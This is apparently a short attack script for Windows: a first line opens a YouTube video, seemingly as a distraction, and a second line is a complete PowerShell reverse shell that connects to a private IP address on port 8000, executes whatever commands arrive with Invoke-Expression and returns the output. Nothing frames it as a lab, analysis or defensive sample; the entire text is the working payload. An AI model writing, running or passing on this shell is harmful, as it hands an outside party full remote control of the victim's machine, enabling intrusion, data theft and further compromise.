start https://www.youtube.com/watch?v=dQw4w9WgXcQ
$c=New-Object Net.Sockets.TCPClient('10.176.163.38',8000);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length))-ne0){$d=([Text.Encoding]::ASCII).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sbt=([Text.Encoding]::ASCII).GetBytes($sb);$s.Write($sbt,0,$sbt.Length);$s.Flush()};$c.Close()
